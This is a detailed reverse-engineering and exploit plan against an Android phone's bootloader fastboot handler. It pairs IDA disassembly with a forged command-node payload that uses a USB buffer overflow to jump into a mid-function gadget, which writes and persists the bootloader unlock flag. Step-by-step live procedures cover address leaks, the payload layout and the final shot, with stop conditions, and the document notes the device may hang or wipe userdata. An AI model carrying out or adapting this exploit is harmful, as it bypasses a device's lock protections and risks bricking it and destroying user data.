# r2_21 — ABL endgame via IDA: mid-entry into `sub_22A08` (unlock byte + persist)

Status: **static analysis only** (no device I/O). All ABL addresses are IDA addresses == RVA ==
file offsets of `root/firmware/abl_unpacked2/abl_pe.efi` (0x75000 B, ImageBase 0). Module
addresses (`vb_dxe.efi`, `175_pe32.bin`) are also file offset == RVA == IDA address.
IDA instances used and closed: ABL `ad785db69cf2`, vb_dxe `2c95516959e1`, 175_pe32 `b0072e38f946`.

Tags: **VERIFIED** = read out of the disassembly/pseudocode this round; **DESIGN** = from
`agent_exploit_design.md` (not re-read this round); **UNVERIFIED** = runtime fact.

---

## 0. Verdict (TL;DR)

The endgame is **solved statically**: the design's "gadget hunt" (§3.4 rank 5) has a hit.

**Forged fastboot command node with `handler = B_ABL + 0x22A84`** — a mid-function entry into
`sub_22A08` (the unlock setter) immediately after its prologue. At that point the code does:

```
22A84: ADRL  X1, unk_6A978            ; 0x6A978, PC-relative -> valid at mid-entry
22A8C: LDRB  W8, [X1,#0xD]            ; byte_6A985 (currently 0)
22A90: CMP   W8, W23,UXTB             ; W23 = dispatcher's unsafe-stack pointer (low byte != 0)
22A94: B.EQ  loc_22B2C
22A98: MOV   W2, #0x998
22A9C: STRB  W23, [X1,#0xD]           ; byte_6A985 := low byte of X23  (nonzero)
22AA0: MOV   W0, #1
22AA4: BL    sub_17E98                ; VB RWDeviceState(op=1, 0x6A978, 0x998) -> persists block
```

* The magic `"ANDROID-BOOT!"` (0x6A978..0x6A984) is **not touched** — only offset +0xD is written.
* `sub_17E98(1, 0x6A978, 0x998)` is the same persistence call the official unlock makes.
* The value written is the low byte of the dispatcher's unsafe-stack pointer `X23`; under the
  DxeCore pool model (payload = page+0x18) it is **0x58** (page-aligned-payload assumption would
  give 0x40). Any nonzero value is accepted: all 15 call sites of `sub_228A8` test
  `==0`/`!=0`, never `==1` (§2.4).
* After the persist the code falls through the rest of `sub_22A08` with the dispatcher's
  registers and **always hits the stack-canary check** (`22CC0: LDR X8,[X26]` with
  X26 = `byte_72410` x `CMP X25,X8` with X25 = X23−8, mismatch) → `BL sub_D774` →
  `"Error: Stack Smashing Detected. Halting..."` + `while(1)`. The device **hangs with no
  reply**; a power cycle is required. The persist is already done.
* On the next boot `sub_22F28` re-reads the block, the magic matches → no re-init; the fastboot
  var `unlocked` (built once at boot in `sub_39AC8` via `sub_228A8`) answers `yes`.

Preconditions: `O24` (window offset of the head command node), `X` (RX base) and `B_ABL`
(leaked by Oracles A/B/C of the design). Residual unknowns are runtime-only (§5).

---

## 1. Re-verified facts (this round, against the binaries)

### 1.1 Dispatcher `sub_395D0` — gate, walk, handler ABI (VERIFIED)

Machine code at 0x39860..0x398C0 (re-read this round):

```
39860: MOV  X0,X20 ; MOV W1,WZR ; BL sub_3B0A0        ; gate(cmd,0)
3986C: CBNZ W0, loc_398D8                              ; -> "permission denied, auth needed."
39870: BL   sub_228A8 ; TST W0,#0xFF ; B.EQ loc_398C8  ; locked?
3987C: MOV  W1,#2 ; MOV X0,X20 ; BL sub_3B0A0 ; CBNZ W0, loc_398D8   ; gate(cmd,2)
3988C: ADD  X21,X26,#(qword_72460-0x72410) ; LDR X21,[X21]           ; node = qword_72460
39890: LDR  X21,[X21]                                  ; next
39894: CBZ  X21, loc_39950                             ; end -> unknown command
39898: LDR  X1,[X21,#8]       ; node->name
3989C: MOV  X0,X20            ; cmd = RX
398A0: LDR  W2,[X21,#0x10]    ; node->len (u32)
398A4: BL   sub_2A56C         ; AsciiStrnCmp(cmd, name, len)
398A8: CBNZ X0, loc_39890
398AC: LDR  W8,[X21,#0x10]    ; len
398B0: LDR  X9,[X21,#0x18]    ; handler
398B4: LDR  X1,[X26,#(qword_72448-0x72410)]   ; X1 = DB (download base)
398B8: LDR  W2,[X26,#(qword_72430-0x72410)]   ; W2 = DL (download received)
398BC: ADD  X0,X20,X8         ; X0 = RX + len
398C0: BLR  X9
```

`loc_398C8` (locked path) calls `gate(cmd,1)` then falls to `loc_3987C` (gate 2). So a normal
command string such as `getvar:version` passes all three gate calls and reaches the walk.

### 1.2 `sub_2A56C` (AsciiStrnCmp): len = 0 always matches (VERIFIED)

```
2A580: CBZ  X2, loc_2A630      ; if Length == 0 -> return 0, no dereference
2A630: MOV  X0, XZR
...
2A5C8: ADRP X8,#dword_43D60 ; LDR W22,[X8] ; ... CMP X22,X19 ; B.CS skip
```
PCD `0x43D60` = `0x000f4240` (1,000,000), `0x43D58` = `0x2f` (ASSERT deadloop enabled). Assert
fires when `Length > 0xf4240` (infinite loop `sub_28594`/`sub_289d4`). So a forged `len` is 0 or
in [1, 0xf4240]; with `len = 0` the name pointer is never dereferenced.

### 1.3 Machine state at the handler call `BLR X9` (VERIFIED from disasm)

Call chain at a normal command (all frames active simultaneously):
`sub_37AAC` (unsafe-stack frame 0x60, 0x37AD0) → `sub_37808` (frame 0x40, 0x3782C) →
`sub_393D0` (frame 0x20, 0x393F0) → `sub_395D0`.
Call sites: 0x37DEC (`sub_37AAC`→`sub_37808`), 0x37A54 (`sub_37808`→`sub_393D0`),
0x3953C (`sub_393D0`→`sub_395D0`, reached from 0x39434 `TBZ byte_72414,#0,loc_39534`).

`sub_395D0` prologue (0x395D0..0x39614):
```
395E8: BL  sub_3E890          ; sub_3E890 -> sub_1370 -> &qword_5C1C0
395EC: LDR X23,[X0]           ; X23 = qword_5C1C0 BEFORE its own 0x60 frame
395F0: BL  sub_3E7F0          ; split fragment: X8=0x57000, leaves X0 unchanged
395F4: SUB X9,X23,#0x60 ; ... ; STR X9,[X0]   ; qword_5C1C0 = X23-0x60
39608: LDR X24,[X8,#0x1A8]    ; X24 = qword_571A8 = 0xC0C0C0C0 (stack canary guard)
395FC: SUB X25,X23,#8         ; X25 = canary slot address (= X23-8)
39714: ADRL X26, byte_72410   ; X26 = 0x72410 (reached on every non-download path)
3965C: MOV X22,X0             ; X22 = strlen("download") = 8 (sub_3EA7C -> sub_2A398)
```

Registers at `BLR X9` (handler entry), for our path (non-download command, `qword_72478 == 0`,
`byte_72417 == 0`):
| reg | value |
|---|---|
| X0 | RX + node->len (0 for len=0 → RX) |
| X1 | DB = qword_72448 |
| W2 | low32(qword_72430) = DL |
| X19 | &qword_5C1C0 |
| X20 | RX |
| X21 | node pointer (X + O24 for the head node) |
| X22 | 8 |
| **X23** | **unsafe-stack top at `sub_395D0` entry** = `qword_5C1C0_at_entry` |
| X24 | 0xC0C0C0C0 (canary guard, `qword_571A8`) |
| X25 | X23 − 8 (canary slot address) |
| X26 | 0x72410 (`byte_72410`) |

`X22` stays 8 on this path: the only writes (`MOV X22,X0` at 0x3976C and 0x39790) are inside
the `qword_72478 != 0` branch (skipped, `CBZ X4,loc_397B0`), and the `byte_72417==1` block only
writes X21.

### 1.4 Unsafe-stack pointer value → what W23 will be (VERIFIED chain, low byte arithmetic)

* `sub_1470` (fastboot entry) at 0x15B0..0x15E4: `v4 = sub_1D14(0x20000);
  qword_5C1C0 = v4 + 0x20000; ... qword_571A8 = 0xC0C0C0C0` (0x15E0: `MOV W9,#0xC0C0C0C0;
  STR X9,[X8,#qword_571A8]`) — the canary guard is a constant, and the unsafe stack is a single
  0x20000-byte pool block.
* `sub_1D14(size)` → `sub_1DCC` (canary fragment) → `sub_1CC0` → `sub_1C44(4, size)` →
  `(*((...*)off_6B330 + 8))(4, size, &buf)` = **gBS->AllocatePool(PoolType=4, size, &buf)**
  (gBS + 0x40), then `sub_428C4` = ZeroMem.
* DxeCore pool model (DESIGN §0.2, from `002_pe32.bin`): block header 0x18 B (`"phd0"`/`"ptal"`),
  payload = block + 0x18; requests larger than the top size class (0x7480) are whole-page
  allocations with the block page-aligned. So `v4 ≡ 0x18 (mod 0x100)` and
  `qword_5C1C0 = v4 + 0x20000`.
* At the handler call (frames 0x60 + 0x40 + 0x20 = 0xC0 active, `sub_395D0` reads X23 before
  subtracting its own 0x60):

  **X23 = v4 + 0x20000 − 0xC0  →  X23 mod 256 = (0x18 − 0xC0) mod 256 = 0x58.**

  (If the pool payload were page-aligned instead, it would be 0x40.) Both nonzero. The value the
  gadget writes to `byte_6A985` is `W23 & 0xFF`, i.e. 0x58. It only has to be nonzero and
  different from the current byte (0).

### 1.5 The device-info block, magic, writers (VERIFIED)

* `unk_6A978`, 0x998 bytes; magic `"ANDROID-BOOT!"` at 0x6A978..0x6A984 (13 B); `byte_6A985` at
  +0xD; `byte_6A986` at +0xE (critical); `byte_6A987` at +0xF (charger screen).
* Only **three** stores to 0x6A985 exist (xrefs to 0x6A985): `0x22A9C` and `0x22C4C` inside
  `sub_22A08`, and `0x23060` in `sub_22F28` (boot re-init).
* `sub_228A8` = `ADRL X8, unk_6A978; LDRB W0,[X8,#0xD]; RET` (raw byte reader).

### 1.6 `sub_17E98` ABI and the VB protocol (VERIFIED)

`sub_17E98(w0=op, x1=buf, w2=size)` at 0x17E98..0x17F3C:
```
17EAC: MOV W21,W2 ; MOV X22,X1 ; MOV W23,W0        ; save size, buf, op
17EB8: BL  sub_1370 ; ...  ; LocateProtocol(gBS+0x140, &qword_55FC0, 0, &loc)
17F28: LDUR X0,[X24,#-0x10]                        ; protocol pointer
17F2C: MOV W1,W23 ; MOV X2,X22 ; MOV W3,W21
17F38: LDR X8,[X0,#8] ; BLR X8                     ; [proto+8](proto, op, buf, size)
```
So the call at 0x22AA4 (`W0=1`, `X1=0x6A978`, `W2=0x998`) is exactly
`RWDeviceState(proto, 1, 0x6A978, 0x998)` in `vb_dxe.efi` (`sub_156C`).

`vb_dxe` details (VERIFIED this round):
* `sub_391C(&flag)`: `sub_37F0()` = `ScmSipSysCall(0x02000604)` (33555972) → security state;
  sets `flag = 1` iff `(state & 0x47) == 0x40`. `sub_38C0` (Is_Device_Secure) uses mask 0x67.
* `sub_156C` (RWDeviceState): op 0 = read, op 1 = write. If `flag != 0` → **Qseecom "keymaster"
  path** (StartApp, commands 514 read_req / 515 write_req with a 4096-byte buffer; the caller
  buffer is copied with `sub_4BA8(..., a4)` = 0x998 bytes). If `flag == 0` → `devinfo` partition
  via `sub_288C` (read) / `sub_2A28` (write), 4096 B.
* `sub_1C24` (Reset_State, vtable slot 0x30): QseecomStartApp("keymaster") +
  `QseecomSendCmd(cmd = 0x10E, 4-byte param, 4-byte response)`.
* Empirical: `refs/backup/devinfo.img` (4 KiB, sde39) is **all zeros** (SHA256 ad7facb2…) and
  `vendor.sys.wt_rpmb_status=1` → the store in use is the keymaster/RPMB path (`flag/*v48 = 1`).
  If the devinfo partition were used, the boot-time write-back would have put the
  `"ANDROID-BOOT!"` block there.

### 1.7 Boot re-init `sub_22F28` (VERIFIED, full file `sub_022F28.c` + disasm 0x23044..0x23070)

1. once per boot (`byte_6B310 & 1`): `sub_17E98(0)` read; error → log `"Unable to Read Device
   Info: %r"` and return (no re-init).
2. `sub_42970(&unk_6A978,"ANDROID-BOOT!",13) == 0` → **return 0, no-op**.
3. mismatch → `SetMem(0x6A978, 2456, 0)`, write magic, zero strings/user key, `v5 =
   sub_18630()` (Is_Device_Secure → `vb_dxe` 0x23E8 → `sub_38C0`: `(state&0x67)==0x40`),
   `byte_6A987=0`, `byte_6A985 = byte_6A986 = (v5==0)`, `byte_6AA08=1`, `sub_17E98(1)`.
   (disasm at 0x23044: `BL sub_18630; TST W0,#0xFF; CSET W8,EQ; STRB W8,[X19,#0xD]`.)

So magic intact + `byte_6A985 != 0` ⇒ the flag survives boot; magic destroyed ⇒ re-init sets
unlock = (secure == 0), which on a locked retail unit (secureboot=yes) is presumably 0.

### 1.8 All consumers of `byte_6A985` (VERIFIED, all 15 `BL sub_228A8` sites + direct readers)

| site | test | consequence |
|---|---|---|
| 0x39870 (dispatcher gate) | `TST W0,#0xFF` → `B.EQ` gate(1)/(2) | nonzero = unlocked |
| 0x3B228 (`sub_3B120` flash) | `TST W0,#0xFF; B.EQ` → "Flashing is not allowed in Lock State" | nonzero = unlocked |
| 0x388CC / 0x39034 / 0x3FFF0 | `TST W0,#0xFF; B.EQ` | nonzero = unlocked |
| 0x2B30 | `TST W0,#0xFF; B.EQ` | nonzero |
| 0x1D8CC (oem device-info) | `TST W0,#0xFF` → "unlocked"/"locked" strings | nonzero |
| 0x3A75C / 0x3D21C | `TST W0,#0xFF; CSEL` string select | nonzero |
| 0x3AB20→0x3AB2C | `AND W8,W0,#0xFF; CMP W8,W21` | compare with **requested** value (0/1) for the "Device already" message — not a gate |
| 0x3FAB4 (`sub_3F5F0` VSM auth) | moved to W25, used as byte in auth request | nonzero |
| 0x3AB20 path is VSM-authed anyway  |
| `sub_B248` (AvbOps `read_is_device_unlocked` callback) | `MOV W8,W0; MOV W0,WZR; STRB W8,[X19]; RET` | raw byte stored in out-bool; AVB treats nonzero as true |
| `sub_1E6C` (0x20C0) | `BL sub_228A8; TST W0,#0xFF; CSET W9,NE` → `*v151 = v157`; logs/branches use `(_BYTE)v157 != 0` (lines 476, 653, 800, 1070) | normalized 0/1, nonzero |

`getvar unlocked`: created **once at boot** in `sub_39AC8:678-684`:
`if (sub_228A8()!=0) v119="yes" else v119="no"; sub_3DB08("unlocked", v119);`
→ in-session `getvar unlocked` is a cached string and would NOT change after an in-RAM write;
it is rebuilt on the next boot from the persisted byte.

**Conclusion:** no consumer requires the flag to be exactly 1; 0x58 behaves as "unlocked"
everywhere.

### 1.9 Oracles A/B/C primitives and the ring-write claim (re-verified)

* Oracle A/B/C rely on: walk + `len=0` early match (verified §1.1/§1.2), the handler call ABI
  (verified §1.1/§1.3), and `AsciiStrnCmp` byte-wise early exit (unchanged from design §2.5).
  The design's scan arithmetic is unchanged; not re-derived here.
* `175_pe32.bin` uncached-allocator claims (DESIGN §3.2) **re-verified structurally**:
  `sub_F32C(size,align)` → `sub_EFC4(4, pages, max(align,0x1000))`, list head `off_18410`;
  node `{base@0x00, aligned@0x08, pages@0x10, type@0x18, used@0x1c, flink@0x20, blink@0x28}`
  (match code 0xEFE0..0xF058: `used==0`, `type==4`, `(base & (align-1))==0`, `pages`);
  callsites 0x3328 (align 0x400), 0x3C98 (0x1000/0x1000), 0x3E68 (size 0x50, align 0x10),
  0x4550 (size 0x50, align 0x10), 0x806C (align 0x400, descriptor). Strategy B (ring write at
  B_ABL+0x6A980) is therefore structurally sound but destroys the magic (every base that covers
  0x6A985 is < 0x6A978) and is in-session only. Strictly superseded by §2.

---

## 2. Endgame candidate: forged node → `handler = B_ABL + 0x22A84`

### 2.1 The gadget (VERIFIED)

`sub_22A08` is the unlock setter (design §4.3; callers `sub_3AAC4` VSM-gated, `sub_1D130`).
Its prologue (0x22A08..0x22A80) saves regs, allocates 0x460 on the unsafe stack, stores the
canary and fills the BCB string fragments. Entering at **0x22A84** skips all of that:

```
22A84: ADRL  X1, unk_6A978          ; X1 = 0x6A978  (PC-relative: works at mid-entry)
22A8C: LDRB  W8, [X1,#0xD]          ; W8 = byte_6A985 (0 on a locked device)
22A90: CMP   W8, W23,UXTB           ; W23 & 0xFF = 0x58 (see §1.4) -> NE
22A94: B.EQ  loc_22B2C
22A98: MOV   W2, #0x998
22A9C: STRB  W23, [X1,#0xD]         ; byte_6A985 := 0x58
22AA0: MOV   W0, #1
22AA4: BL    sub_17E98              ; RWDeviceState(proto, 1, 0x6A978, 0x998)  -> PERSISTED
22AA8: CBZ   X0, loc_22B2C          ; 0 = EFI_SUCCESS
```

No instruction before 0x22AA4 depends on the skipped prologue: X1 is loaded by the ADRL itself,
W23 is the dispatcher's X23, W2/W0 are immediates. Nothing clobbers X1 between the ADRL and the
STRB.

### 2.2 What happens after the persist (VERIFIED)

* `CBZ X0, loc_22B2C` (sub_17E98 returns 0 on success).
* `22B2C: BL sub_18730` = Reset_State: `sub_1E64()`=1, `sub_1E5C()`=2 (≠3) → LocateProtocol →
  `[proto+0x30]` → vb_dxe `sub_1C24` → Qseecom cmd 0x10E. This is also the step the official
  unlock (`sub_22A08` a1=0,a2=1) executes right after persisting, so it cannot erase the block.
* If `sub_18730` returns 0 → `loc_22BA0`:
  `gBS->SetMem(X24−0x448, 0x440, 0)` = `SetMem(0xC0C0BC78, 0x440, 0)` because X24 (the
  dispatcher's canary guard `qword_571A8`) is the constant **0xC0C0C0C0**. 0xC0C0BC78 is
  presumably unmapped → data abort; if it were mapped, the code continues into the BCB
  `"recovery\n--wipe_data\n--reason=MasterClearConfirm\n--locale=en_US\n"` copy at
  0xC0C0BCB8 (`sub_291CC`) and `sub_17FA8` / `loc_184A0` (write misc BCB) — a possible
  wipe_data side effect on the next boot (the same thing a normal unlock does).
* If `sub_18730` returns nonzero → `22B34`: `TST W23,#0xFF` (0x58 → Z=0) → `CSET W8,EQ` = 0;
  `CBZ W22` (W22=8, not taken); `LDRB W9,[X1,#0xE]` = byte_6A986 (0) == W8 → `B.EQ loc_22C90`
  → optional log → `22CC0`.
* **`22CC0` epilogue**: `LDR X8,[X26]` (X26 = 0x72410, the dispatcher's register, not
  `sub_22A08`'s own frame pointer) → `CMP X25,X8` (X25 = X23−8 = heap address; [0x72410] = the
  8 flag bytes at byte_72410..72417, tiny) → `B.NE loc_22D18` → `BL sub_D774` → optional
  `"Error: Stack Smashing Detected. Halting..."` → `while(1)` (sub_D774 is a `while(1)` loop).

Net: **persist first, hang afterwards.** No fastboot reply is sent.

### 2.3 The endgame shot

Given `O24`, `X`, `B_ABL` from Oracles A/B/C:

```
RX (first 0x100000 bytes) = "getvar:version\0"   ; any command that passes the gate
window[O24+0x00] = 0            (next, 8 B)
window[O24+0x08] = 0            (name: never dereferenced because len == 0)
window[O24+0x10] = 0            (len, u32) + 4 pad bytes 0
window[O24+0x18] = B_ABL + 0x22A84   (handler, 8 B)
L = O24 + 0x20 ; N = 0x100000 + L ; send one bulk-OUT, last packet short
```

`N % 512 = (0x38 + 0x80·i) mod 0x200 ∈ {0x38, 0xB8, 0x138, 0x1B8} ≠ 0` for every
`O24 = 0x18 + 0x80·i` → the transfer always ends in a short packet; no ZLP needed.
With `fastboot_rawusb.py overflow` the window bytes are `--patch` at buffer offsets
`0x100000+O24+0x18` (8 B little-endian `B_ABL+0x22A84`); `--size N --cmd "getvar:version"`
(or an equivalent payload file).

Expected result: **no reply** (timeout / USB silent). Power-cycle; then
`fastboot getvar unlocked` → `yes`, `fastboot oem device-info` → unlocked.

---

## 3. Ranked endgame paths (with evidence / why rejected)

| # | path | evidence | verdict |
|---|---|---|---|
| 1 | **forged node → handler `B_ABL+0x22A84`** (§2) | disasm 0x22A84..0x22AA8; X23 = v4+0x20000−0xC0 → 0x58; `sub_17E98` ABI; all consumers zero/nonzero | **PRIMARY** — single shot, magic preserved, persists via the same call as official unlock; device hangs after persist |
| 2 | Strategy B: uncached node corruption → EP ring 0x50 B write at `B_ABL+0x6A980` (ring offset 5 = 0x6A985) | 175_pe32 `sub_F32C`/`sub_EFC4` node + callsites re-verified | in-session only; **destroyed magic** → next boot re-init sets unlock=(secure==0) (locked on secure unit); ring byte value unverified. Superseded by #1 |
| 3 | boot re-init path at `0x23060` (`sub_22F28`): `byte_6A985 = (sub_18630()==0)` | disasm 0x23044..0x23068 | needs Is_Device_Secure()==0; on this unit secureboot=yes → presumably 1 → locked. Not usable |
| 4 | `sub_228F8` (`oem off-mode-charge` / `oem enable/disable-charger-screen`) | 0x228F8 sets only byte_6A987 and calls `sub_17E98(1)` | persistence trigger only; does not set 0x6A985 |
| 5 | `sub_23190` WriteRollbackIndex | `(u32)idx < 0x20` unsigned check; array 0x6B210 | negative index blocked; cannot reach 0x6A985 |
| 6 | `sub_23298` StoreUserKey | handler W1 = low32(DB) huge → length check fails | blocked by handler ABI |
| 7 | VSM auth path (`sub_3AAC4`/`sub_3F5F0`/`vsm unlock`) | DESIGN §5 of vsm findings: session gate `sub_3F468()==1`, RSA/AVB signed request | cannot forge |
| 8 | direct `sub_22A08`/`sub_17E98` via forged node (`len` 1..0xf4240) | `W0 = low32(RX+len)` never 0/1 | blocked (design §3.0) |
| 9 | flash handler bypass | `sub_3B120` re-checks `sub_228A8()==0` at 0x3B228 | denied when locked |
| 10 | in-RAM writes only (ring/any) | — | lost on reset unless persisted; #1 persists itself |

Nothing else in ABL holds an "unlock" boolean consumed by AVB: the vbmeta/secure state comes
from SCM (`readSecurityState`) / vb_dxe; the only writable state granting unlocked is
`byte_6A985` (critical `byte_6A986` is only printed / compared to the requested value).

---

## 4. Minimal next live experiment + stop conditions

**Before any shot (harmless):** `fastboot getvar unlocked` (expect `no`), `fastboot oem
device-info`, and `oem get_bk_log` → look for `"Unable to Read Device Info"` /
`"Device Magic does not match"` strings in the boot log. Absence of "Unable to Read" is weak
positive evidence that the device-info read (keymaster/RPMB path) works, which is the
assumption behind the persist (§5).

**Step 1 (minimal, zero addresses): Phase 1 trigger shot** — `N = 0x100010`,
`rx = "getvar:version\0"`, window bytes zero. Expect the normal `OKAY<version>`. If a
reset/disconnect appears, stop.

**Step 2: Oracle A** — `C = 0x18 + 0x80·i` from `0x100018`; `N = 0x100000+C+0x14`,
`rx = "00001000\0"`, window zeros; on `DATA00001000` send 0x1000 bytes and read OKAY.
Stop conditions: unexpected `FAIL` text, a reset (record last-good C, **stop**, don't scan
blindly), no hit ≤ 0x200000 (case A — no node in window, overflow unusable).

**Step 3: Oracle B** — lattice guesses `Xg` (`0x9FE52000−0x1000k`, `0xA00F9000−0x1000k`), forged
node `{next=0, name=Xg+0x100, len=32}`; expect `DATA00001000` when `Xg == X`. A reset removes a
candidate/band; if no DATA ever → stop.

**Step 4: Oracle C** — byte-wise compare of the handler pointer at `G = X+O24+0x18`
(= B_ABL+0x3D920; byte0=0x20, byte1 ∈ {0x09,0x19,…,0xf9}, byte2 full, byte3 ∈ {0x58..0x5B}).
`B_ABL = leaked − 0x3D920`; sanity range 0x58900000..0x5B100000. If out of range → stop.

**Step 5: the endgame shot of §2.3** (only after O24, X, B_ABL are all confirmed by DATA
replies). Send and wait ≤ ~5 s: **expect no reply**.

**Step 6: power-cycle, boot to fastboot, verify**:
* `fastboot getvar unlocked` → **yes** (rebuilt at boot by `sub_39AC8` from `sub_228A8`).
* `fastboot oem device-info` → unlocked: yes.
* If `no`: either the persist failed or the magic was lost → capture `oem get_bk_log`; do not
  loop shots blindly.

**Stop / abort conditions:** any unexpected fastboot reply after the Step-5 shot (means the
forged node was not reached or the path differed) — stop and analyse; unexpected reply/disconnect
in Phase 1; Oracle A miss/noise; Oracle C pointer outside the ABL range; `getvar unlocked` still
`no` after reboot (store path assumption failed). Before the shot: back up userdata — if
0xC0C0BC78 is mapped, the tail of `sub_22A08` can write the wipe_data BCB (normal unlock
behaviour); if unmapped, the device dies in the data abort right after the persist.

---

## 5. Residual uncertainty (cannot be settled statically)

1. **Does the boot-time device-info read succeed on this unit?** The all-zero `devinfo.img`
   backup and `wt_rpmb_status=1` say the keymaster/RPMB path is in use, but whether the store
   currently holds a valid `"ANDROID-BOOT!"` block (so the RAM copy has the magic at shot time)
   is runtime state. If the read fails (`sub_22F28` returns before re-init), the RAM block might
   be zero and our write would persist a magicless block → next boot re-init → locked. Check via
   the boot log strings before shooting.
2. **Is 0xC0C0BC78 (X24−0x448) mapped in ABL's MMU?** If mapped, `SetMem(…,0x440,0)` zeroes
   memory there and the BCB wipe path may run (possible userdata wipe on next boot); if not, a
   data abort. Either way the persist already happened and the device does not return to
   fastboot.
3. **Exact low byte of the unsafe-stack pointer** (0x58 under the DxeCore page+0x18 payload
   model, 0x40 if payloads were page-aligned). Only needs to be nonzero. If it were 0, the
   `B.EQ` at 0x22A94 would be taken and the 0x22B34 path would instead set `byte_6A986=1`
   (critical unlock) and persist — detectable via `oem device-info` ("critical unlocked: yes",
   "unlocked: no") after reboot.
4. **Reset_State (Qseecom cmd 0x10E) vs. the stored block**: it is part of the official unlock
   flow (`sub_22A08` after persisting), so it cannot erase the just-written block; exact TEE
   semantics not inspected.
5. No consumer of `byte_6A985` requires the value 1 exactly (all 15 `sub_228A8` call sites +
   the AvbOps callback `sub_B248` + `sub_1E6C` store test zero/nonzero; only `sub_3AB2C`
   compares against the *requested* value 0/1 for a message).

---

## Appendix — key addresses (ABL unless stated)

| item | value |
|---|---|
| `sub_395D0` dispatcher: walk / handler call | 0x3988C..0x398C0 |
| gate calls in dispatcher | 0x39860 (`sub_3B0A0`), 0x398C8 (W1=1), 0x3987C (W1=2) |
| `sub_2A56C` AsciiStrnCmp: len=0 return | 0x2A580 `CBZ X2` → 0x2A630 `MOV X0,XZR` |
| PCDs | 0x43D60 = 0xf4240; 0x43D58 = 0x2f |
| frames: `sub_37AAC` / `sub_37808` / `sub_393D0` | 0x60 (0x37AD0) / 0x40 (0x3782C) / 0x20 (0x393F0) |
| call sites of the chain | 0x37DEC, 0x37A54, 0x3953C |
| `sub_395D0` X23 load / frame store / X24 load / X25 / X26 | 0x395EC / 0x39600 / 0x39608 / 0x395FC / 0x39714 |
| `sub_1470` unsafe-stack alloc + guard | 0x15D8 `sub_1D14(0x20000)`; 0x15E0–0x15E4 `qword_571A8 = 0xC0C0C0C0` |
| `sub_1D14` → `sub_1CC0` → `sub_1C44` → gBS+0x40 AllocatePool, `sub_428C4` ZeroMem | 0x1D14, 0x1CC0, 0x1C44, 0x428C4 |
| `sub_17E98` ABI (op=W0, buf=X1, size=W2; proto+8) | 0x17EAC..0x17F3C |
| `sub_22A08` gadget | 0x22A84..0x22AA8; epilogue 0x22CC0; sub_D774 call 0x22D18 |
| `sub_18730` Reset_State caller | 0x22B2C; vb_dxe `sub_1C24` (Qseecom cmd 0x10E) |
| `sub_22F28` boot re-init; store byte_6A985 | 0x22F28; 0x23044 `BL sub_18630`, 0x23060 `STRB` |
| device-info block | 0x6A978; magic +0; byte_6A985 +0xD; byte_6A986 +0xE; byte_6A987 +0xF |
| `sub_228A8` / `sub_228B8` | 0x228A8 (byte_6A985) / 0x228B8 (byte_6A986) |
| canary guard / slot | `qword_571A8` = 0xC0C0C0C0; `sub_D774` 0xD774 |
| `unlocked` var node (boot) | `sub_39AC8` 678–684 → `sub_3DB08("unlocked","yes"/"no")` |
| `devinfo` partition VB path (vb_dxe) | `sub_288C` read / `sub_2A28` write; flag `sub_391C` `(state&0x47)==0x40` |
| keymaster VB path (vb_dxe) | `sub_156C`; Qseecom cmd 514/515; Reset_State `sub_1C24` cmd 0x10E |
| uncached allocator node (175) | `sub_F32C` 0xF32C, `sub_EFC4` 0xEFC4, match 0xEFE0..0xF058, list `off_18410` |
| endgame handler address | **B_ABL + 0x22A84** |
